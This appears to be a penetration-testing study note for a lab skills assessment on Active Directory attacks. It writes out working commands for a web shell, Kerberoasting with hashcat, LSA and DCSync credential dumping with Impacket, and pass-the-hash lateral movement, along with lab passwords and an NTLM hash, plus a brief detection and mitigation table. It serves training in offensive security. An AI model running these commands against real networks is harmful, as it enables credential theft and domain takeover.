```markdown
---
tags:
  - cpts
  - penetration-testing
  - ad-enumeration-attacks
date: "2023-10-18"
status: complete
difficulty: advanced
---

# AD Enumeration & Attacks - Skills Assessment Part I

> **🎯 Objective:** Complete a comprehensive practical evaluation of Active Directory enumeration and attack techniques.

---

## 📋 Overview

**Skills Assessment Part I** provides a thorough practical assessment covering the entire attack chain from initial web access to full domain compromise. This includes pivoting, credential dumping, Kerberoasting, ACL abuse, and DCSync attacks.

**Key Concepts:**
- Web Shell Access
- Meterpreter Session Management
- Network Pivoting with SOCKS Proxy
- Active Directory Enumeration (PowerView)
- Kerberoasting
- Credential Extraction (LSA Secrets Dumping)
- Privilege Analysis (ACL Rights)
- Domain Takeover

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Discover web shell upload directory and access it
http://TARGET_IP/uploads/antak.aspx
```

### Service-Specific Enumeration
```bash
# Enumerate SPNs using PowerView
Import-Module .\PowerView.ps1
Get-DomainUser * -SPN | select samaccountname
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak web application security allowing shell uploads | High | Critical |
| Insecure service accounts with weak passwords | Medium | High |
| Misconfigured ACLs granting excessive privileges | Low | Medium |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Web Shell Access
```bash
# Execute commands in the web shell to access flag.txt
cat c:\users\administrator\desktop\flag.txt
```

### Attack Vector 2: Kerberoasting
```powershell
# Enumerate SPNs and extract TGS hashes
Get-DomainUser * -SPN | get-domainspnticket -format hashcat
hashcat -m 13100 tgs_file /usr/share/wordlists/rockyou.txt
```

### Attack Vector 3: Credential Dumping
```bash
# Use Impacket to dump LSA secrets and find cleartext credentials
proxychains impacket-secretsdump INLANEFREIGHT/svc_sql:lucky7@172.16.6.50
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use DCSync to escalate privileges and access the domain controller
proxychains impacket-secretsdump INLANEFREIGHT/tpetty:Sup3rS3cur3D0m@inU2eR@172.16.6.3 -just-dc-user administrator
```

### Persistence & Lateral Movement
```bash
# Use SOCKS proxy and Impacket to pivot through the network
proxychains impacket-wmiexec administrator@172.16.6.3 -hashes aad3b435b51404eeaad3b435b51404ee:27dedb1dab4d8545c6e1c66fba077da0
```

---

## 🗺️ Exam Mental Model

```text
Web Shell Access → Meterpreter Session → Network Pivoting → Kerberoasting → 
     ↓                    ↓                    ↓               ↓
Initial Flag        System Privileges    Internal Network   svc_sql Hash
     ↓                    ↓                    ↓               ↓
Credential Dumping → Cleartext Discovery → Privilege Analysis → Domain Takeover
     ↓                    ↓                    ↓               ↓
   MS01 Flag           tpetty User         DCSync Rights    Final Flag
```

> [!SUCCESS] AD Enumeration Rule of Thumb
> Always use PowerView for comprehensive enumeration and Impacket tools for reliable exploitation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Web Shell Uploads | WAF rules to block suspicious uploads | Proper web application security practices |
| Kerberoasting | Monitor unusual TGS requests | Strong service account passwords and regular audits |
| Credential Dumping | Logon events for unexpected activity | Regularly review LSA secrets and ACL configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use PowerView for comprehensive Active Directory enumeration.
> 2. Impacket tools are reliable for credential dumping and privilege escalation.
> 3. Network pivoting is essential for lateral movement.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Kerberoasting Attacks]]
- [[Credential Dumping Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: Inlanefreight
- [ ] CTF Challenge: Kerberoast and DCSync
- [ ] Reproduce exploit manually without tools
```